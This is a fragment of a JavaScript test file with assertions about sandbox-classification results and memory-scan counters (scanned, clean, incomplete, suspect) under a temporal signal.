    const wrong = Object.fromEntries(list.filter(([, r]) => r.said.lines.some(s => s !== r.said.sandbox)).map(([name, r]) => [name, r.said]));
    assert.deepEqual(wrong, {});
    assert.ok(list.filter(([, r]) => r.said.sandbox === 'run').length >= 8);
  });
  await check('a temporal signal moves the scan to the suspects, whichever counter it was in', temporal, r => {
    for (const k of ['full', 'partial', 'passive']) assert.deepEqual(r[k].memory, { scanned: 1, clean: 0, incomplete: 0, suspect: 1 }, k);
  });
};
